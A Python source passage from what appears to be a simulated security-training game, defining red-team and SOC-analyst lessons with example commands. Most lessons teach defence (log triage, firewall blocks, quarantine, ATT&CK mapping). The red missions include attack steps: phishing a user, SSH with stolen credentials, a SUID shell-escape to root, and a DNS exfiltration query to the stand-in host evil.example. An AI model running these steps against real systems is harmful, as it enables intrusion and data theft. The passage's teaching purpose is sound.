 "hints": ["hunt <your idea> — e.g. hunt someone is beaconing out slowly. Then look for it, don't wait for an alert.", "Check ALL the logs: auth, web, DNS, IPv6. The hidden thing is quiet — a slow beacon, a few DNS queries, a new account.", "Contain what YOU found, then answer the report questions honestly — 'nothing found, here's my evidence' is also a result."],
 "quiz": [
   ("What is the difference between triage and threat hunting?", ["no alert", "hunt", "proactive", "before"], "Triage reacts to an alert. Hunting goes looking BEFORE the alarm — hypothesis first, evidence second."),
   ("If you hunt and find nothing, was the hunt wasted?", ["no", "evidence", "ruled out"], "No. Ruling something out with evidence is a result — it tells the SOC that area is clean, for now."),
 ],
 "debrief": """DEBRIEF — B13
You hunted without an alert and found something real — or proved
an area clean, with evidence. That is threat hunting: hypothesis,
evidence, conclusion. It is the opposite of waiting for the queue,
and it is what catches the attackers who never trigger an alarm.
+200 pts. v0.3 campaign complete.""",
},

]

RANKS = [(0, "Intern"), (100, "Junior Analyst"), (250, "Analyst"), (450, "Senior Analyst"), (650, "Threat Hunter"), (800, "SOC Legend")]

def rank_for(points):
    r = "Intern"
    for threshold, name in RANKS:
        if points >= threshold: r = name
    return r

def load_save():
    try:
        with open(SAVE_FILE) as f: return json.load(f)
    except Exception: return {"completed": [], "points": 0, "hints_used": 0}
def save_save(s):
    try:
        with open(SAVE_FILE, "w") as f: json.dump(s, f, indent=2)
    except Exception: pass


# ------------------------------------------------------------------ lessons
# Every objective has a mini-lesson. 'hint' teaches the NEXT incomplete
# objective: what to do, why it matters, and the exact command to try.
LESSONS = {
"R1": {
 "whois": {"title": "whois — who owns this domain?",
   "do": "Look up who registered halcyon.shop and when.",
   "why": "Before you touch a target you check it is really in scope, and you learn who runs it. In defence, a domain registered yesterday by a hidden owner is a classic phishing tell.",
   "try": "whois halcyon.shop"},
 "dig": {"title": "dig — turn a name into an IP",
   "do": "Ask DNS what IP halcyon.shop points to.",
   "why": "Everything on a network talks to IPs, not names. If you know the IP you can scan it, and later a defender can block it. A domain pointing at an unexpected country or host is a red flag.",
   "try": "dig halcyon.shop"},
 "nmap": {"title": "nmap -sV — what doors are open, and what's behind them?",
   "do": "Scan halcyon.shop for open ports and service versions.",
   "why": "An open port is a door. Port 22 is SSH, 80/443 is the website. The version matters most: Apache 2.4.49 is old and has known holes, so an attacker knows exactly what to try next. Defenders patch old versions for this reason.",
   "try": "nmap -sV halcyon.shop"},
},
"R2": {
 "osint": {"title": "OSINT — learn about people before you email them",
   "do": "Read the employee list and company notes in osint/.",
   "why": "Attackers don't guess — they research. Sarah works in Finance and opens invoice emails fast, so an invoice lure is believable to her and would look silly to IT. Defenders: what you post publicly is what an attacker uses against you.",
   "try": "cat osint/employees.txt"},
 "lure": {"title": "The lure — urgency + a look-alike domain",
   "do": "Read the phishing template and spot what's wrong with it.",
   "why": "Good phishes use urgency ('OVERDUE — act now') so you click before you think, and a domain that looks right at a glance: halcyon-support.net is NOT halcyon.shop. Train your eye to read the domain, not the logo.",
   "try": "cat templates/invoice.txt"},
 "send": {"title": "Sending the phish (simulator)",
   "do": "Send the invoice lure to Sarah with the team's phishing simulator.",
   "why": "Real pentest teams use tools like GoPhish to test staff safely — no real harm, but you get real proof of who clicks. That's how a company learns it needs training and MFA, instead of learning it from a real breach.",
   "try": "gophish send --target sarah@halcyon.shop --template invoice"},
 "creds": {"title": "Captured creds — one password, full access",
   "do": "Read the captured credentials.",
   "why": "Sarah typed her real password into a fake login page. One reused password is now the key to the whole store — and she uses it everywhere. This is why password managers + unique passwords + MFA matter.",
   "try": "cat loot/creds.txt"},
},
"R3": {
 "ssh": {"title": "ssh — log in to a remote machine",
   "do": "Log in to halcyon.shop as Sarah with her stolen password.",
   "why": "SSH is how admins manage servers remotely. If an attacker has a valid username and password, SSH just lets them in — the server can't tell a thief from the real Sarah. MFA is the control that would have stopped this.",
   "try": "ssh sarah@halcyon.shop"},
 "sudo": {"title": "sudo -l — what can this user run as root?",
   "do": "List what Sarah is allowed to run as root.",
   "why": "sudo -l is the first thing you run after getting in, on both sides. It shows the exact privileges this account has. Sarah can run one tool as root — that one line is the whole privilege-escalation path.",
   "try": "sudo -l"},
 "suid": {"title": "SUID — files that run as their owner",
   "do": "Find files with the SUID bit set.",
   "why": "A SUID file runs as its OWNER, not as you. If the owner is root and the program lets you run commands, you just became root. find / -perm -4000 lists them — 4000 is the SUID permission bit. Admins audit this list regularly.",
   "try": "find / -perm -4000"},
 "root": {"title": "The escalation — a tool with a shell escape",
   "do": "Run the backup tool with --shell and get a root shell.",
   "why": "The backup tool is SUID root AND has a --shell option that drops you to a shell. So the shell runs as root. This is a misconfiguration, not magic: a backup tool never needs to give anyone a shell. Least privilege would have prevented it.",
   "try": "/usr/local/bin/backup-tool --shell"},
 "flag": {"title": "Planting the flag — proof you were root",
   "do": "Write a file into /root/ — a folder only root can write to.",
   "why": "In a pentest, the flag file is your evidence: 'I got root, here's proof, now fix it.' Writing to /root only works as root, so if this command succeeds, you really are root. In real life you'd report it and stop — never damage anything.",
   "try": "echo pwned > /root/flag.txt"},
},
"B1": {
 "read": {"title": "Read the email — headers first, body second",
   "do": "Read the suspicious email, including its headers.",
   "why": "The body is designed to fool you; the headers tell the truth. From: can be faked, but Received: shows the real sending server and IP. Always check the sender domain character by character before you trust anything else.",
   "try": "cat inbox/urgent-invoice.eml"},
 "domain": {"title": "Investigate the domain — dig + whois",
   "do": "Look up halcyon-support.net with dig and whois.",
   "why": "dig tells you the IP it points to, whois tells you who registered it and when. This one was registered YESTERDAY, is privacy-protected, and points at a shady IP — three red flags in ten seconds, without ever clicking the link.",
   "try": "dig halcyon-support.net"},
 "curl": {"title": "curl -I — peek without clicking",
   "do": "Fetch just the headers of the suspicious link.",
   "why": "Clicking a phishing link in a browser can download malware or log you in to a fake site. curl -I only asks for the headers, so you can see it's a fake login page safely from the terminal. Safe investigation is a core SOC habit.",
   "try": "curl -I http://halcyon-support.net/invoice/4471"},
 "quar": {"title": "Quarantine — move it out of the inbox",
   "do": "Move the email into quarantine/ so nobody else can click it.",
   "why": "Triage isn't done when you know it's a phish — it's done when nobody else can fall for it. Moving it to quarantine removes it from the inbox while keeping it as evidence. mv is the containment step here.",
   "try": "mv inbox/urgent-invoice.eml quarantine/"},
},
"B2": {
 "grep": {"title": "grep — filter a haystack down to the needles",
   "do": "Show only the failed-login lines in auth.log.",
   "why": "Logs are huge and mostly boring. grep keeps only lines matching a word — here 'Failed' — so 70+ lines become just the attacks. SOC analysts live in grep: filter first, think second.",
   "try": "grep Failed /var/log/auth.log"},
 "count": {"title": "The SOC pipeline — grep | awk | sort | uniq -c",
   "do": "Count failed logins per IP, worst first.",
   "why": "One command each: grep filters, awk picks the IP field ($11), sort groups identical IPs together, uniq -c counts them, sort -nr ranks them. The top line is your attacker. This one pipeline answers 'who is attacking us most?' on any log.",
   "try": "grep Failed /var/log/auth.log | awk '{print $11}' | sort | uniq -c | sort -nr"},
 "accepted": {"title": "Accepted after 47 failures = compromised",
   "do": "Find the successful login in the same log.",
   "why": "Failed logins are noise — attackers try thousands. The line that matters is 'Accepted password for sarah from 185.220.101.47' AFTER 47 failures. That means the guessing worked. A success from an unusual IP, at 23:41, is your incident.",
   "try": "grep Accepted /var/log/auth.log"},
 "ps": {"title": "ps aux — what's running right now?",
   "do": "List all running processes.",
   "why": "After a break-in, look for processes that don't belong: high CPU, a strange name, running from /tmp (legit software doesn't live there). PID 1337, /tmp/.miner at 89% CPU, is the attacker's miner — that's the smoking gun.",
   "try": "ps aux"},
 "ss": {"title": "ss -tuna — who is this machine talking to?",
   "do": "List network connections.",
   "why": "Malware phones home. ss shows ESTABLISHED connections — here, one to 185.220.101.47 on port 4444, the attacker's callback. That IP + port is an IOC: block it, hunt for it on every other machine too.",
   "try": "ss -tuna"},
},
"B3": {
 "block": {"title": "iptables — block the attacker IP",
   "do": "Drop all traffic from 185.220.101.47 at the firewall.",
   "why": "Containment first: stop the bleeding before you clean up. Blocking the IP cuts the attacker's callback and stops them getting back in the same way. Do this BEFORE you kill processes or reset passwords, or they just reconnect.",
   "try": "iptables -A INPUT -s 185.220.101.47 -j DROP"},
 "kill": {"title": "kill — stop the malicious process",
   "do": "Kill the miner by its PID.",
   "why": "kill <PID> stops one running process. You found PID 1337 with ps aux — now stop it so it stops mining and stops using your CPU. Killing the process doesn't remove the malware file, but it stops the active harm.",
   "try": "kill 1337"},
 "lock": {"title": "passwd -l — lock the stolen account",
   "do": "Lock Sarah's account so the stolen password stops working.",
   "why": "The attacker knows Sarah's password, so until you lock the account they can just log back in. passwd -l disables the login immediately. After the incident she gets a new, unique password — and MFA, so a stolen password alone is never enough again.",
   "try": "passwd -l sarah"},
},
"B4": {
 "queue": {"title": "alerts — open the queue", "do": "List all alerts waiting for triage.", "why": "A SOC shift starts with a queue, not a single incident. You cannot investigate everything at once, so you list first, then prioritise by severity. The queue is your workload — learn to read it at a glance.", "try": "alerts"},
 "investigate": {"title": "investigate — read the evidence before you decide", "do": "Open one alert and read what the system actually saw.", "why": "Never triage from the title alone. The title says 'failed logins' — the evidence says how many, from where, for whom, and whether one succeeded. Decisions made from titles are how real attacks get closed as noise.", "try": "investigate AL-101"},
 "critical-first": {"title": "Severity — CRITICAL first, always", "do": "Triage the CRITICAL alert before the MEDIUM and LOW ones.", "why": "Severity is impact x likelihood. A CRITICAL alert is an active attack on something important; a LOW alert is expected noise. If you start with LOW, the real attack runs free while you are busy. Order is a skill, not a preference.", "try": "triage AL-101 true-positive"},
 "triage-real": {"title": "True positive — a real attack", "do": "Call the real attacks true-positive and escalate them.", "why": "A true positive means the alert matches real malicious activity: many failures then a success from a foreign IP, or a workstation phoning out at 3am. Escalating it gets Incident Response involved while there is still time to contain it.", "try": "triage AL-101 true-positive"},
 "triage-noise": {"title": "False positive — legit activity, noisy alert", "do": "Call the noise false-positive and close it.", "why": "A false positive is an alert on legitimate activity — an admin travelling, a nightly backup, a scheduled scanner. Closing it correctly saves the IR team hours. But only close it AFTER you checked the evidence, never from the title.", "try": "triage AL-103 false-positive"},
 "escalate": {"title": "escalate — hand a real incident up", "do": "Escalate a true positive to Incident Response.", "why": "Escalation is not 'someone else's problem' — it is how a SOC brings in the people with containment powers. You escalate with evidence: the IP, the user, the timeline. A good escalation gets action in minutes.", "try": "escalate AL-101"},
 "close": {"title": "close — clear the noise, keep the evidence", "do": "Close a false positive so the queue stays clean.", "why": "Closing is a decision, not a delete. The alert stays in history, so if the same 'noise' turns out to be real later, you can reopen it. A clean queue means the next real alert is visible instead of buried.", "try": "close AL-103"},
},
"B5": {
 "rule-ioc": {"title": "IOC rule — catch a known bad thing", "do": "Create a rule that fires on a known indicator: the old attacker IP.", "why": "An IOC rule is the fastest detection you can write: 'if you see 185.220.101.47, alert'. It is precise and has almost no false positives — because it only fires on that one exact thing. That precision is also its weakness.", "try": "rule new ioc-rule"},
 "rule-beh": {"title": "Behavioural rule — catch a pattern", "do": "Create a rule that fires on attacker behaviour, not an identity.", "why": "Behavioural rules look for what the attacker DOES: many failed logins then a success, a process running from /tmp. No IP or name is in the rule, so changing IP does not help the attacker. Harder to write, much harder to evade.", "try": "rule new behaviour-rule"},
 "test-ioc": {"title": "Test the IOC rule on a fresh log", "do": "Run the IOC rule against a log from a DIFFERENT attacker.", "why": "A rule is only as good as its test. The fresh log has a new attacker with a new IP — and the IOC rule gets 0 hits. It did not break; it did exactly what it was written to do. It just cannot see a stranger.", "try": "rule test ioc-rule"},
 "test-beh": {"title": "Test the behavioural rule on a fresh log", "do": "Run the behavioural rule against the same fresh log.", "why": "Same log, same new attacker — the behavioural rule FIRES, because the pattern (many failures, then a success) is identical even though the IP changed. That is the difference between an IOC and a behaviour, shown, not told.", "try": "rule test behaviour-rule"},
 "read-log": {"title": "Read the fresh log yourself", "do": "Look at the test log with your own eyes before trusting a rule.", "why": "Rules are tools, not oracles. Reading the log yourself teaches you what the rule saw and what it missed. An analyst who cannot read a log cannot tell a good rule from a bad one.", "try": "cat /var/log/test-auth.log"},
},
"B6": {
 "map-phish": {"title": "T1566.001 — spearphishing link", "do": "Map the phishing email to its ATT&CK technique.", "why": "ATT&CK gives every attack step a number. T1566.001 means 'spearphishing, by link' — the .001 is the sub-technique for a link (vs an attachment). Anyone reading your report knows exactly what happened, without your whole story.", "try": "map phishing T1566.001"},
 "map-valid": {"title": "T1078 — valid accounts", "do": "Map the stolen-password login to its technique.", "why": "The login itself was not phishing — the phishing was how the password was stolen. The LOGIN was T1078: a valid account used by the wrong person. Separating the two steps is how you see the attack chain clearly.", "try": "map valid-accounts T1078"},
 "map-privesc": {"title": "T1068 — exploitation for privilege escalation", "do": "Map the SUID escalation to its technique.", "why": "T1068 is using a flaw to get higher privileges than you should have. The backup tool's --shell was the flaw. Naming it T1068 tells the next defender exactly what to fix: remove the shell escape, remove the SUID bit.", "try": "map privesc T1068"},
 "map-callback": {"title": "T1071 — command and control", "do": "Map the callback to the attacker server.", "why": "T1071 is the malware phoning home. The miner and beacon talking to 185.220.101.47:4444 is not random traffic — it is command and control. Blocking that IP/port at T1071 cuts the attacker's leash.", "try": "map callback T1071"},
 "timeline": {"title": "timeline — the attack as a chain", "do": "Build the full attack timeline from your mappings.", "why": "A timeline turns scattered alerts into a story: recon, then phishing, then login, then escalation, then mining, then callback. Defenders use it to find the earliest step they could have stopped — and to stop the next attack there.", "try": "timeline"},
},
"B7": {
 "triage": {"title": "Triage blind — decide from evidence, not memory", "do": "Triage the real alert in tonight's queue.", "why": "Tonight's alerts look familiar, but the attacker is different. Triage from THIS alert's evidence — its IP, its user, its timing — not from what B2 taught you. Memory is a shortcut; evidence is the job.", "try": "alerts"},
 "find-ip": {"title": "Find the NEW attacker IP", "do": "Search the logs fresh and find tonight's IP.", "why": "The old IP (185.220.101.47) is history. Tonight's IP is in the logs in front of you — in failed logins, in web requests, or in a connection. Grep for the pattern, not the old answer, and the new IP will stand out the same way the old one did.", "try": "grep Failed /var/log/auth.log"},
 "find-entry": {"title": "Find how they got in", "do": "Find tonight's entry point: a user, a webshell, or a domain.", "why": "Every attack has a door. Last time it was Sarah's phished password. Tonight it might be Mike's brute-forced login, or a webshell uploaded through the old Apache, or Priya's reset phish. The entry point decides what you fix — password, patch, or training.", "try": "grep Accepted /var/log/auth.log"},
 "contain": {"title": "Contain what YOU found", "do": "Block tonight's attacker IP at the firewall.", "why": "Containment is the same skill as B3, with different data. Block the IP you actually found tonight — blocking the old IP does nothing, the new attacker is not using it. Contain the incident in front of you.", "try": "iptables -A INPUT -s <tonights-IP> -j DROP"},
 "stop": {"title": "Stop the process / lock the account / remove the webshell", "do": "Stop tonight's foothold, whatever form it took.", "why": "Blocking the IP stops them coming back; stopping the process, locking the account, or deleting the webshell stops what is already inside. Do both, or the attack just resumes from the foothold you left behind.", "try": "kill <pid>"},
},

"B8": {
 "ip6-addr": {"title": "ip -6 addr — list IPv6 addresses", "do": "Show this host's IPv6 addresses.", "why": "ip -6 addr shows what ip addr hides in plain sight: this host has a global IPv6 address (2001:db8::5) as well as IPv4. If you never look, you never know the second network exists — and neither does your defence.", "try": "ip -6 addr"},
 "dig-aaaa": {"title": "dig AAAA — the IPv6 DNS record", "do": "Ask DNS for the IPv6 address of halcyon.shop.", "why": "A is IPv4, AAAA is IPv6 — four As because the address is four times as long (128 bits vs 32). A host can have both records, and an attacker can use either one. Check both, always.", "try": "dig AAAA halcyon.shop"},
 "find-ip6": {"title": "Find the attacker in IPv6 logs", "do": "Search the auth log for IPv6 addresses.", "why": "IPv6 addresses are long and full of colons, so grep for the pattern (2001:db8) rather than the whole address. The log lines look the same as IPv4 — failed logins, then a success — just with a longer address.", "try": "grep 2001:db8 /var/log/auth.log"},
 "ss6": {"title": "ss -6 — IPv6 connections", "do": "List IPv6 network connections.", "why": "ss without -6 shows IPv4 only. ss -6 shows the IPv6 connections — including the attacker's callback, which is invisible in the IPv4 view. Same command, different stack, different truth.", "try": "ss -6"},
 "block-ip6": {"title": "ip6tables — block an IPv6 address", "do": "Drop the attacker IPv6 at the firewall.", "why": "iptables only blocks IPv4. ip6tables is its IPv6 twin — same syntax, different table. Blocking the IPv4 address does nothing to an IPv6 attacker, and vice versa. Block the address you actually found.", "try": "ip6tables -A INPUT -s 2001:db8:85a3::8a2e:370:7334 -j DROP"},
},
"B9": {
 "grep-dns": {"title": "grep the DNS log", "do": "Find queries to the suspicious domain.", "why": "DNS logs are boring until they are not. Grep for the parent domain and the tunnel appears: dozens of queries, all to one domain, all with long random labels. One query is nothing; the pattern is everything.", "try": "grep evil.example /var/log/dns.log"},
 "count-dns": {"title": "Count DNS queries per domain", "do": "Rank domains by query count.", "why": "sort | uniq -c turns a log into a leaderboard. Normal domains get a handful of queries; the tunnel domain gets hundreds. Counting is how you tell 'busy' from 'exfiltrating'.", "try": "grep evil.example /var/log/dns.log | sort | uniq -c"},
 "dig-dns": {"title": "dig the parent domain", "do": "Look up where evil.example points.", "why": "The subdomains are the data; the parent domain is the destination. Digging it gives you the IP to block — the one address that stops the whole tunnel, instead of chasing each subdomain.", "try": "dig evil.example"},
 "find-proc": {"title": "Find the tunnelling process", "do": "List processes and find the DNS tool.", "why": "Logs tell you WHAT happened; ps tells you WHO is doing it right now. The tunnelling tool (dnscat) is a process you can kill — kill the process and the queries stop, even before you block the domain.", "try": "ps aux"},
 "stop-dns": {"title": "Kill it and block it", "do": "Kill the tunnelling process and block its IP.", "why": "Two halves of containment: kill stops the active tunnel, blocking stops it reconnecting. Do one without the other and the attacker just restarts — or reconnects from the same foothold.", "try": "kill 3041"},
},
"B10": {
 "hash": {"title": "sha256sum — fingerprint the file", "do": "Compute the file's SHA-256 hash.", "why": "A hash is a fingerprint of the file's exact contents. Change one byte and the hash changes completely. That is why hashes, not filenames, identify malware — a file can be renamed in a second, its hash cannot be faked.", "try": "sha256sum /tmp/invoice.pdf.exe"},
 "intel": {"title": "Compare to threat intel", "do": "Check the hash against the known-bad list.", "why": "Threat intel is a list of hashes (and IPs, domains) seen in real attacks. Your hash matching the list is proof, not suspicion — this exact file has been seen before, doing bad things. No match does not mean clean, but a match means act.", "try": "cat /home/analyst/intel/hashes.txt"},
 "strings": {"title": "strings — read a binary without running it", "do": "Print the readable text inside the file.", "why": "strings shows URLs, IPs, commands and messages hidden in a binary — without executing a single instruction. It is safe investigation: you learn what the malware talks to, while it stays inert.", "try": "strings /tmp/invoice.pdf.exe"},
 "filetype": {"title": "file — what is it really?", "do": "Ask the system what kind of file this is.", "why": "Filenames lie; file headers do not. invoice.pdf.exe is not a PDF — file says ELF executable. Double extensions (.pdf.exe) are a classic trick to make malware look like a document.", "try": "file /tmp/invoice.pdf.exe"},
 "quarantine": {"title": "Quarantine — move it, don't delete it", "do": "Move the bad file to quarantine.", "why": "Quarantine removes the file from where it can run, while keeping it as evidence. Deleting it destroys the evidence — and if you quarantined the WRONG file, you just broke a legit document. Hash first, quarantine second, and only the bad one.", "try": "mv /tmp/invoice.pdf.exe quarantine/"},
},
"B11": {
 "find-travel": {"title": "Impossible travel — two places, one account", "do": "Find both logins for sarah in the auth log.", "why": "One account, two far-apart cities, five minutes apart. No human travels that fast — so one of the logins is the attacker. Impossible travel is one of the strongest single signals in a SOC, because it needs no malware at all to spot.", "try": "grep sarah /var/log/auth.log"},
 "find-hop": {"title": "Lateral movement — follow the hop", "do": "Find the workstation's hop to the finance DB.", "why": "Attackers rarely stop at the first machine. They hop: workstation to server to database, using each login to reach the next. The DB log showing a login FROM the workstation is the hop — the moment one compromise became three.", "try": "grep 10.0.0.23 /var/log/db.log"},
 "lock-acct": {"title": "Lock the account everywhere", "do": "Lock sarah's account so the stolen password stops working.", "why": "Locking one host does not help if the attacker can log in elsewhere with the same password. Lock the ACCOUNT, not the machine — then force a password reset and MFA, so a stolen password alone is never enough again.", "try": "passwd -l sarah"},
 "block-sg": {"title": "Block the attacker's IP", "do": "Block the Singapore IP at the firewall.", "why": "The Singapore login is the attacker's foothold. Blocking its IP stops them coming back the same way, while you clean up. The London login was Sarah — do not block her, or you lock out the victim too.", "try": "iptables -A INPUT -s 203.0.113.99 -j DROP"},
 "ps-check": {"title": "Check the DB host for a foothold", "do": "List processes and look for a beacon.", "why": "After a hop, check the new host for a foothold — a beacon process calling home. If you only lock the account and never check the DB host, the beacon stays, and the attacker stays with it.", "try": "ps aux"},
},
"B12": {
 "find-locked": {"title": "Find the encrypted files", "do": "Find every .locked file.", "why": "find with -name '*.locked' shows how far the ransomware has spread, in seconds. The count tells you whether you caught it early or late — and whether the backup will need to restore a little or everything.", "try": "find /home/sarah -name '*.locked'"},
 "read-note": {"title": "Read the ransom note — after containment starts", "do": "Read what the attacker is demanding.", "why": "The note tells you the deadline and the payment — information, not instructions. Never pay on the note's say-so, and never spend your first minutes reading it while files keep encrypting. Contain first, read second.", "try": "cat /home/sarah/README.txt"},
 "kill-enc": {"title": "Kill the encryptor", "do": "Kill the ransomware process.", "why": "The encryptor is a process, and processes can be killed. Every second it runs, more files lock. Killing it does not decrypt anything — but it stops the bleeding, which is the only thing that matters in minute one.", "try": "kill 5041"},
 "isolate": {"title": "Isolate the host", "do": "Block the attacker's IP so it cannot spread or phone home.", "why": "Ransomware spreads to neighbours and phones home for keys. Isolating the host — blocking its traffic — stops both. An isolated host is a contained incident; a connected one is an outbreak.", "try": "iptables -A INPUT -s 198.51.100.44 -j DROP"},
 "backup": {"title": "Verify the backup before you trust it", "do": "Check the backup's hash.", "why": "A backup you never tested is not a backup — it might be old, incomplete, or encrypted too. The hash proves this copy is the clean one you think it is. Only restore a backup you have verified.", "try": "sha256sum /backup/invoices-2026-11-14.tar.gz"},
},
"B13": {
 "hypothesis": {"title": "Hypothesis — hunt with a question, not a queue", "do": "State what you think is happening, in one sentence.", "why": "Hunting starts with a hypothesis, not an alert: 'someone is beaconing out slowly'. A good hypothesis is specific enough to test — it tells you which logs to read and what would prove you wrong. 'Something is wrong' is not a hypothesis.", "try": "hunt someone is beaconing out slowly"},
 "find-hidden": {"title": "Find the hidden IOC", "do": "Search all the logs for the hidden indicator.", "why": "The hidden attack is quiet — a slow beacon, a few DNS queries, a new account. It will not appear in the alert queue, so you have to go looking: grep across auth, web, DNS and IPv6 logs, and compare what you find against what is normal.", "try": "grep 198.51.100.23 /var/log/auth.log"},
 "find-foothold": {"title": "Find the foothold", "do": "Find the process, file, or account the attacker is using.", "why": "An IOC is an address; a foothold is how they stay in. A beacon process, a webshell file, a second account — find the foothold and you find what to remove. Remove the IOC without the foothold and they just come back.", "try": "ps aux"},
 "contain-hunt": {"title": "Contain what you found", "do": "Block, kill, or lock — whatever fits what you found.", "why": "Hunting ends the same way triage does: contain what you actually found, with evidence. A hunt that ends in 'I think something is wrong' with no action and no evidence is not finished — report what you found, and what you ruled out.", "try": "iptables -A INPUT -s <IP> -j DROP"},
},
"B14": {
 "timeline-order": {"title": "Timeline — the attack as a chain", "do": "Put the campaign's events in attack order.", "why": "A timeline turns scattered alerts into a story: recon, then phishing, then login, then escalation, then mining, then containment. The order matters — it shows what caused what, and where the next attack could be stopped earliest.", "try": "timeline"},
 "indicators": {"title": "Indicators — name what you found, exactly", "do": "Name the attacker IP, phish domain, user, miner PID and callback port from the evidence.", "why": "Indicators are the facts other defenders act on. One wrong digit in an IP and they block an innocent host — or miss the attacker entirely. Check each one against the logs, don't recite last week's.", "try": "indicators <ip> <domain> <user> <pid> <port>"},
 "report": {"title": "The incident report — write it so the next analyst can act", "do": "Write the report: what happened, timeline, indicators, impact, fix.", "why": "An incident isn't over when it's contained — it's over when it's written down. The report is what the next shift, the manager, and the fix list all work from. If it names the wrong IP or skips the timeline, it gets sent back.", "try": "report"},
},
"R4": {
 "dig6": {"title": "dig AAAA — IPv6 recon", "do": "Look up the IPv6 record for the target.", "why": "Recon over IPv6 is a separate job from IPv4 recon. A target can have a whole IPv6 surface — hosts, ports, services — that an IPv4-only scan never sees. Check AAAA before you declare a target 'fully scanned'.", "try": "dig AAAA halcyon.shop"},
 "nmap6": {"title": "nmap -6 — scan over IPv6", "do": "Scan the target over IPv6.", "why": "nmap -6 is the same scan on a different stack. The open ports may be identical — or the IPv6 host may run services the IPv4 host does not. Either way, you cannot claim you tested a host until you tested both stacks.", "try": "nmap -6 halcyon.shop"},
 "ping6": {"title": "ping6 — does it answer?", "do": "Confirm the IPv6 host is alive.", "why": "Ping is the simplest reachability check: if it answers, the address is live and routable. A host that answers on IPv6 but was never in your IPv4 inventory is a host nobody is defending.", "try": "ping6 2001:db8::5"},
},
"R5": {
 "read-notes": {"title": "DNS exfiltration — how the tunnel works", "do": "Read the exfiltration notes.", "why": "DNS exfiltration hides data in subdomains: each query carries a chunk, and the attacker reassembles it on their DNS server. It works because DNS is allowed everywhere — the firewall sees 'just DNS' and waves it through.", "try": "cat /home/ghost/osint/dns-exfil.txt"},
 "exfil": {"title": "Exfiltrate via DNS", "do": "Send data out hidden in a DNS query.", "why": "dig secretdata.evil.example does not look like theft — it looks like a DNS lookup. But the subdomain IS the data, and the attacker's server logs every query. That is the whole tunnel, in one command.", "try": "dig secretdata.evil.example"},
 "check-log": {"title": "See yourself in the defender's log", "do": "Check the DNS log for your queries.", "why": "Every exfiltration leaves evidence — here, your queries in the DNS log. A defender counting queries per domain will find you the same way you found the tunnel in B9. Knowing what you leave behind is how you learn to spot it.", "try": "grep evil.example /var/log/dns.log"},
},
}

def show_lesson(mission_id, key):
    les = LESSONS.get(mission_id, {}).get(key)
    if not les: return None
    print(f"\n--- LESSON: {les['title']} ---")
    print(f"WHAT: {les['do']}")
    print(f"WHY:  {les['why']}")
    print(f"TRY:  {les['try']}")
    print("---")
    return les

# ------------------------------------------------------------------ game loop
POINTS = {"R1": 100, "R2": 100, "R3": 150, "B1": 100, "B2": 150, "B3": 150, "B4": 150, "B5": 150, "B6": 150, "B7": 200, "B8": 150, "B9": 150, "B10": 150, "B11": 150, "B12": 200, "B13": 200, "R4": 100, "R5": 100, "B14": 200}

def show_objectives(mission, done):
    print("\nOBJECTIVES:")
    for key, text, _ in mission["objectives"]:
        print(f"  {'[x]' if key in done else '[ ]'} {text}")
    print()

def _apply_campaign_blue(mission, camp, fs, sh):
    ip, pid, port = camp["attacker_ip"], camp["miner_pid"], camp["callback_port"]
    dom, user = camp["domain"], camp["target_user"]
    # live evidence: the link domain, logs, inbox and process list all come from the campaign
    NET["halcyon-support.net"] = {
        "ip": ip,
        "whois": "Domain: halcyon-support.net\nRegistrar: Cheap Domains R Us\nCreated: 2026-11-13  (YESTERDAY — brand new!)\nRegistrant: Privacy Protected\nName Server: ns1.shady-dns.ru",
        "dig": f"halcyon-support.net.  60  IN  A  {ip}",
        "nmap": f"Nmap scan report for halcyon-support.net ({ip})\nHost is up.\n\nPORT     STATE SERVICE\n{port}/tcp open  unknown  <-- callback / C2 port",
    }
    NET[ip] = {"ip": ip, "whois": f"inetnum: {ip}\ncountry: RU\nabuse: abuse@shady-host.example  (multiple abuse reports)",
               "dig": ";; connection timed out; no servers could be reached",
               "nmap": f"Nmap scan report for {ip}\nHost is up.\n\nPORT     STATE SERVICE\n{port}/tcp open  unknown"}
    if mission["id"] in ("B2", "B3"):
        fs.put("/var/log/auth.log", campaign_auth_log(camp))
        fs.put("/var/log/apache2/access.log", campaign_access_log(camp))
        sh.ps_override = campaign_ps(camp)
        sh.ss_override = campaign_ss(camp)
    if mission["id"] == "B1":
        eml = fs.read("/home/analyst/inbox/urgent-invoice.eml") or ""
        fs.put("/home/analyst/inbox/urgent-invoice.eml", eml.replace("185.220.101.47", ip))
    # objectives / quiz / hints now check the CAMPAIGN values, not the canned ones
    if mission["id"] == "B1":
        mission["objectives"] = [
            ("read", "Read the suspicious email: cat inbox/urgent-invoice.eml", lambda sh: _output_has(sh, ["urgent-invoice.eml"], "halcyon-support.net")),
            ("domain", "Investigate the link domain: dig or whois halcyon-support.net", lambda sh, _ip=ip: _output_has(sh, ["dig", "halcyon-support.net"], _ip) or _output_has(sh, ["whois", "halcyon-support.net"], "2026-11-13")),
            ("curl", "Peek at the link safely: curl -I http://halcyon-support.net/...", lambda sh: _output_has(sh, ["curl", "halcyon-support.net"], "fake login")),
            ("quar", "Quarantine it: mv inbox/urgent-invoice.eml quarantine/", lambda sh: "quarantined" in sh.flags),
        ]
    elif mission["id"] == "B2":
        mission["objectives"] = [
            ("grep", "Find the failures: grep Failed /var/log/auth.log", lambda sh, _ip=ip: _output_has(sh, ["grep", "failed", "auth.log"], "Failed password") or _output_has(sh, ["grep", "failed", "auth.log"], _ip)),
            ("count", "Count attackers: ... | sort | uniq -c ...", lambda sh, _ip=ip: _pipeline_has(sh, "grep", "awk", "sort", "uniq -c") and _output_has(sh, ["uniq -c"], _ip)),
            ("accepted", "Find the successful login: grep Accepted /var/log/auth.log", lambda sh, _ip=ip: _output_has(sh, ["grep", "accepted", "auth.log"], _ip)),
            ("ps", "List processes: ps aux — find the weird one", lambda sh: _output_has(sh, ["ps"], ".miner")),
            ("ss", "Check connections: ss -tuna — find the callback", lambda sh, _ip=ip: _output_has(sh, ["ss"], _ip)),
        ]
        mission["quiz"] = [
            ("Which IP attacked Sarah's account?", [ip], f"{ip} — 47 failed logins, then one success. That's the IOC. Write it down."),
            ("Which PID is the miner, and where is it running from?", [str(pid), "/tmp"], f"PID {pid}, /tmp/.miner, 89% CPU. Legit software doesn't run from /tmp like that.", "all"),
        ]
        mission["hints"] = [
            "grep Failed /var/log/auth.log — then pipe it: | awk '{print $11}' | sort | uniq -c | sort -nr  ($11 is the IP field)",
            "One IP has 47 failures then a success: grep Accepted /var/log/auth.log — find it in the log, don't recite the old one.",
            f"ps aux — look for PID {pid}, high CPU, running from /tmp. ss -tuna — look for ESTAB to {ip}:{port}",
        ]
